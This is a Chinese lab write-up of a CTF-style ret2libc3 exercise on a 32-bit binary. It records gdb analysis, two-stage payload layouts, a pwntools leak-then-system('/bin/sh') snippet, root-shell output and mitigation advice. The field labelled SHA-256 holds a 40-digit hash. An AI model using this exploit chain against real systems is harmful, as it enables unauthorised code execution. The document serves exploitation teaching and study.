# 实验 06 ret2libc3 记录

| 项目 | 记录 |
| --- | --- |
| 日期 | 2026 年 11 月 29 日 |
| 样本 | [experiments/06_ret2libc3/ret2libc3](../experiments/06_ret2libc3/ret2libc3) |
| SHA-256 | `c0ad441ebd58b907740c1919460c37bb99bb65df`（样本）；libc 为 `/lib/i386-linux-gnu/libc.so.6`，glibc 2.39（Ubuntu 24.04，证据文件含两者哈希） |
| 环境 | Ubuntu 24.04.5 LTS on WSL2，内核 6.6.87.2，glibc 2.39，GNU readelf 2.42，pwntools 4.15.1 |
| 利用脚本 | [experiments/06_ret2libc3/exp6.py](../experiments/06_ret2libc3/exp6.py) |
| 非交互验证 | [experiments/06_ret2libc3/verify.py](../experiments/06_ret2libc3/verify.py) |
| 原始证据 | [elf](../evidence/06_ret2libc3_elf.txt)、[两阶段偏移实测](../evidence/06_ret2libc3_offset.txt)、[调试记录](../evidence/06_ret2libc3_debug.txt)、[成功结果](../evidence/06_ret2libc3_shell.txt) |

## 结论

- 样本是 32 位 i386 动态链接 ELF：`No PIE`、`Partial RELRO`、`No canary`、`NX enabled`。
- 与 ret2libc2 相比难度再升级：动态符号表里**连 `system` 都没有**（只有 `printf`/`gets`/`puts`/`setvbuf`/`__libc_start_main`），也没有 `/bin/sh`。但 libc 里两者都有，问题是 libc 基地址被 ASLR 随机化。
- 课件第 59–65 页思路（多次劫持控制流）：
  1. **第一阶段泄露**：`puts(puts@got)` 打印 GOT 中 puts 的真实地址，返回到 `main` 再来一轮；`libc_base = leaked_puts - puts_offset`；
  2. **第二阶段利用**：已知 libc 基地址后，直接 `system("/bin/sh")`（地址都取自 libc）。
- 本机实测的关键坑：**两阶段覆盖偏移不同**——第一次 112（`0x70`），第二次 104（`0x68`）。用 112 会 `SIGSEGV` 在 `0x41414141`；用 104 才能命中。差值 8 来自 `main` 被重新进入的方式（`call` vs `ret`）与 `and esp,0xfffffff0` 对齐指令的相互作用，gdb 对两次进入的 `buf`/`ebp` 都做了实测（见 offset 证据）。
- 五次 ASLR 开启的完整验证全部成功，泄露的基地址与 `/proc/<pid>/maps` 逐一核对一致。

## 保护机制与 ELF 观察

| 项目 | 实测证据 | 结论 |
| --- | --- | --- |
| 文件格式 | `ELF32`、小端、`Intel 80386`、动态链接、`INTERP=/lib/ld-linux.so.2`、带调试信息且未剥离 | 32 位动态链接样本 |
| 装载段 | `LOAD 0x08048000 R E 0x884`、`LOAD 0x08049f08 RW 0x1dc` | 代码段可执行；数据段只读不执行 |
| 栈 | `GNU_STACK … RW` | 栈不可执行 |
| NX | `checksec: NX enabled` | shellcode 路线失效 |
| PIE | `Type: EXEC`，`No PIE (0x8048000)` | PLT/GOT/字符串地址固定；随机的是 libc 加载基址 |
| RELRO | 有 `GNU_RELRO`，无 `BIND_NOW`/`FLAGS` | Partial RELRO，GOT 可写且可读 |
| Canary | `No canary found` | 无栈保护 |
| ASLR | `/proc/sys/kernel/randomize_va_space` 为 `2` | libc 基址每次运行都变，必须泄露 |
| 输入 | `main` 中直接调用 `gets@plt` | 无界读入是漏洞来源 |

动态符号表（注意没有 `system`）：

```text
UND printf@GLIBC_2.0     → printf@plt = 0x08048430
UND gets@GLIBC_2.0       → gets@plt   = 0x08048440
UND puts@GLIBC_2.0       → puts@plt   = 0x08048460
UND __libc_start_main    → 0x08048490@plt
UND setvbuf@GLIBC_2.0    → 0x080484a0@plt
```

GOT 表（`objdump -R`）：`puts@GLIBC_2.0 → 0x0804a018`（`R_386_JUMP_SLOT`）。程序开头 `puts("No surprise anymore…")` 已经调用过 `puts`，所以在 `main` 返回前 `puts@got` 已由动态链接器填好真实地址，直接读它就能泄露（这正是课件第 62 页"通过劫持 puts 函数，让它输出 libc 的基地址"的落点）。

libc（glibc 2.39）内偏移（`readelf -sW` / `strings -tx`）：

| 符号 | libc 内偏移 | 说明 |
| --- | --- | --- |
| `puts` | `0x77fa0` | WEAK，`GLIBC_2.0` |
| `system` | `0x50420` | WEAK，`__libc_system` |
| `"/bin/sh"` | `0x1c3de8` | `.rodata`，gdb 内存读取确认内容 |

## 输入路径与覆盖偏移

`main`（完整反汇编见 elf 证据）：

```text
0804866b: mov    DWORD PTR [esp],0x8048740
08048672: call   puts@plt            ; "No surprise anymore, system disappeard QQ."
08048677: mov    DWORD PTR [esp],0x804876b
0804867e: call   printf@plt          ; "Can you find it !?"
08048683: lea    eax,[esp+0x1c]      ; buf
08048687: mov    [esp],eax
0804868a: call   gets@plt            ; 无界读入
0804868f: mov    eax,0x0
08048694: leave
08048695: ret
```

`main` 序言里有一条对齐指令：

```text
8048618: push   ebp
8048619: mov    ebp,esp
804861b: and    esp,0xfffffff0      ; 16 字节对齐
804861e: add    esp,0xffffff80      ; esp -= 0x80
...
8048683: lea    eax,[esp+0x1c]      ; buf = esp+0x1c
```

因此 `buf = (ebp & ~0xf) - 0x80 + 0x1c`，而返回地址在 `ebp+4`，所以覆盖偏移：

```text
offset = (ebp+4) - buf = (ebp & 0xf) + 0x68
```

第一次进入（被 `__libc_start_main` **call**）：gdb 实测 `ebp=0xffffd2d8`，`ebp & 0xf = 8` → 偏移 `0x70 = 112`。
第二次进入（被我们的链 **ret** 回来）：gdb 实测 `ebp=0xffffd2e0`，`ebp & 0xf = 0` → 偏移 `0x68 = 104`。

两次进入时 `esp` 的 16 字节对齐余量不同，`and esp,0xfffffff0` 把差值吸收进帧布局，导致同一函数两次执行的"buf 到返回地址距离"不同。这正是本题最大的坑：**第一阶段的偏移不能照抄给第二阶段**。

## 两阶段 payload

第一阶段（偏移 112）：

```text
[A×112][puts@plt][main][puts@got]
```

执行流：`main` 的 `ret` → `puts@plt`；`puts` 的参数是 `puts@got`，打印其中存放的 libc 真实地址（4 字节，无 `\0` 截断问题，但会连带打印后续 GOT 项直到遇到 0，所以只取前 4 字节）；`puts` 返回到 `main`，重新打印 banner 并等待输入。

第二阶段（偏移 104）：

```text
[A×104][system][0xdeadbeef][binsh]
```

`system` 与 `binsh` 都由泄露的基地址算出：`system = base + 0x50420`，`binsh = base + 0x1c3de8`。

exp 脚本（[exp6.py](../experiments/06_ret2libc3/exp6.py)）核心：

```python
leaked = u32(p.recv(4))          # puts 泄露的 GOT 内容
libc_base = leaked - libc.symbols['puts']
p.sendline(b'A'*104 + p32(base+system) + p32(0xdeadbeef) + p32(base+binsh))
```

课件提示的替代路线（第二阶段用 `gets` 把 `/bin/sh` 写进 `buf2` 再调用 `system`，即 ret2libc2 的收尾）同样可行，测试中也验证过。

## 调试过程（详见 debug 证据）

1. 直接沿用 112 偏移跑第二阶段 → `SIGSEGV` 在 `0x41414141`；崩溃时栈转储显示链整体悬在返回槽上方 8 字节（`[esp+0]` 是填充尾巴，`[esp+4]` 才是 system）。
2. 在 `main` 的 `ret`（`0x08048695`）下断点，两次命中的返回槽内容：
   - 第一次：`[esp] = 0x08048460`（`puts@plt`，链正确）；
   - 第二次：`[esp] = 0x41414141`（还是填充数据）——直接证明 `ret` 吃掉的是填充。
3. 泄露值与 `/proc/<pid>/maps` 的 libc 基地址逐次核对，全部一致。
4. 改用 104 偏移后拿到 shell（`PWNED_FIXED`、`uid=0(root)`）。

调试中还有一个小教训：在 `run` 之前对 libc 里的地址下断点会报 `Cannot insert breakpoint`（libc 尚未加载、地址未映射），`run` 直接中止。要在断点处观察 libc 内部，应先停在 `main`，再对 libc 地址设断点。

## 验证结果

`verify.py` 连续五次（ASLR=2）全部成功，每次泄露的基地址都不同且计算正确（完整输出见 shell 证据，示例）：

```text
[*] leaked puts = 0xf7d22fa0
[*] libc base   = 0xf7cab000
[*] system = 0xf7cfb420, "/bin/sh" = 0xf7e6ede8
PWNED
uid=0(root) gid=0(root) groups=0(root)
[verify] libc_base = 0xf7cab000, system = 0xf7cfb420, binsh = 0xf7e6ede8, result = OK
```

shell 退出后进程回落到占位地址触发 `SIGSEGV`（`exit code -11`），属预期。

## 与前后实验的关系

- ret2libc1：`system@plt` 与 `/bin/sh` 都是现成的。
- ret2libc2：`/bin/sh` 没了，用 `gets` 写一个。
- ret2libc3（本实验）：`system` 和 `/bin/sh` 都没了，先泄露 libc 基地址再从 libc 取。
- 这一题把"PLT/GOT 延迟绑定 + ASLR + 返回地址覆盖"串成完整链条，也是后续 ret2dlresolve（进阶题）的直接铺垫。

## 防护与修复

- 根因仍是 `gets` 无界读入；改用 `fgets` 并处理超长输入、读取失败与换行。
- 泄露能成立的前提是 GOT 可读且 `puts` 已解析。Full RELRO（`BIND_NOW`）让 GOT 只读，但**不能**阻止本泄露（内容还在）；真正的对策是让 libc 基地址不可预测地被泄露——例如绝不把 GOT 地址当参数传给输出函数的调用路径，编译期无法根除，只能靠消除无界读入。
- Canary 可在返回地址被改写前拦截；PIE 会连 PLT/GOT 一起随机化，配合 Full RELRO 显著抬高门槛。
- 系统层面：`vsyscall/x32` 之类历史兼容特性、以及把 `system` 留在 libc 中（默认如此）都是 ret2libc 系列的长期攻击面；容器/沙箱环境可用 seccomp 限制 `execve`。

## 截图与演示证据

| 截图 | 保留的输出 | 建议图注 |
| --- | --- | --- |
| 图 1 | `file`、`checksec` | ret2libc3 保护机制（NX、No PIE、No canary、Partial RELRO） |
| 图 2 | `readelf --dyn-syms` 无 `system`、`objdump -R` 的 `puts@got` | "要素彻底缺失"与泄露目标 |
| 图 3 | libc 内 `puts`/`system` 偏移与 `/bin/sh` 偏移 | 从 libc 取地址的依据 |
| 图 4 | gdb 两次断点的 `offset = 112` 与 `offset = 104` | 两阶段偏移差异的实测 |
| 图 5 | `ret` 处两次 `[esp]` 的值（`0x8048460` vs `0x41414141`） | 第二次 ret 吃掉填充的直接证据 |
| 图 6 | `verify.py` 输出泄露值与 `uid=0(root)` | 泄露 + ret2system 成功 |

## 参考

- 课件第 59–65 页：ret2libc3 思路、PLT/GOT 延迟绑定过程（图自《深入理解计算机系统》3rd）。
- 基础 ROP 教程（课件第 4 页）：<https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/>。
- ret2libc 示例（含泄露 libc 的 pwntools 写法）：<https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/>。
